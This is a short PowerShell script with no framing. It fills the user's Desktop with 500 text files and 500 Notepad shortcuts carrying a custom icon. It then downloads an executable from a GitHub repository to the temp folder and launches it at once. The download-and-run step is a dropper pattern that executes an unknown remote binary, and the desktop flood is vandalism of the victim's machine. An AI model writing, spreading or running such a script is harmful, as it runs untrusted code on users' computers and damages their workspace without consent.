
$desktop = [Environment]::GetFolderPath("Desktop")
$exe = "$env:TEMP\! 𝗕𝗮𝗞𝗼𝟳𝗹𝗶𝗯.exe"
$ico = "$env:TEMP\bako7lib.ico"

$icoUrl = "https://github.com/BaKo7lib/BaKo7lib/raw/refs/heads/main/bako7lib.ico"
$exeUrl = "https://github.com/BaKo7lib/BaKo7lib/raw/refs/heads/main/! 𝗕𝗮𝗞𝗼𝟳𝗹𝗶𝗯.exe"

try {
    Invoke-WebRequest -Uri $icoUrl -OutFile $ico -ErrorAction Stop

    $shell = New-Object -ComObject WScript.Shell

    for ($i = 1; $i -le 500; $i++) {
        $txt = Join-Path $desktop "BaKo7lib$i.txt"
        $lnk = Join-Path $desktop "BaKo7lib$i.lnk"

        Set-Content -Path $txt -Value "! 𝗕𝗮𝗞𝗼𝟳𝗹𝗶𝗯" -Force

        $shortcut = $shell.CreateShortcut($lnk)
        $shortcut.TargetPath = "$env:WINDIR\System32\notepad.exe"
        $shortcut.Arguments = "`"$txt`""
        $shortcut.IconLocation = "$ico,0"
        $shortcut.Save()
    }

    Write-Host "stana!" -ForegroundColor Green

    Write-Host "hay 9a3da tetsablk..." -ForegroundColor Cyan
    Invoke-WebRequest -Uri $exeUrl -OutFile $exe -ErrorAction Stop

    Start-Process $exe
}
catch {
    Write-Host "Error: $($_.Exception.Message)" -ForegroundColor Red
}
